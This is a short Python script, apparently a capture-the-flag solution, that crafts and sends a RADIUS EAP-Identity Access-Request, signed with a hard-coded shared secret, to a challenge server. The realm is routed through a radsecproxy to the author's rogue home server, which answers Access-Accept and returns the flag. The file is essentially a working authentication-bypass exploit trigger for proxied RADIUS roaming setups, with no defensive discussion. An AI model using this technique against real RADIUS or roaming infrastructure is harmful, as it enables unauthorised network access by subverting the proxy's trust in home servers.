#!/usr/bin/env python3
# Public trigger: EAP-Identity Access-Request to the challenge FreeRADIUS.
# realm roam.jeromegroup.org -> proxied -> radsecproxy -> (our rogue home server) -> Access-Accept -> flag.
import hashlib, hmac, os, socket, struct

HOST = "tearoam.teagod.tech"
PORT = 1812
SECRET = b"testing123"
REALM = b"roam.jeromegroup.org"

def attr(t, v): return bytes([t, len(v) + 2]) + v

def parse(pkt):
    i, out = 20, []
    while i < len(pkt):
        t, l = pkt[i], pkt[i+1]
        if l < 2: break
        out.append((t, pkt[i+2:i+l])); i += l
    return out

identity = b"user@" + REALM
eap = bytes([2, 0]) + struct.pack(">H", 5 + len(identity)) + bytes([1]) + identity  # EAP-Response/Identity

ident = os.urandom(1)[0]
auth = os.urandom(16)
# build with zeroed Message-Authenticator, then fill it (HMAC-MD5 over whole packet w/ secret)
body0 = attr(1, identity) + attr(79, eap) + attr(80, b"\x00" * 16)
pkt0 = bytes([1, ident]) + struct.pack(">H", 20 + len(body0)) + auth + body0
ma = hmac.new(SECRET, pkt0, hashlib.md5).digest()
body = attr(1, identity) + attr(79, eap) + attr(80, ma)
pkt = bytes([1, ident]) + struct.pack(">H", 20 + len(body)) + auth + body

s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.settimeout(15)
print(f"[*] sending EAP-Identity user@{REALM.decode()} -> {HOST}:{PORT}", flush=True)
s.sendto(pkt, (HOST, PORT))
try:
    resp, _ = s.recvfrom(4096)
except socket.timeout:
    print("[-] no response (proxy still discovering / home server unreachable?)"); raise SystemExit(1)
print(f"[*] got RADIUS code={resp[0]} (2=Accept 3=Reject 11=Challenge)")
for t, v in parse(resp):
    if t == 18:  # Reply-Message
        print("REPLY-MESSAGE:", v.decode(errors="replace"))
    if t == 79:  # EAP-Message
        print("EAP-Message present (code %d)" % (v[0] if v else 0))
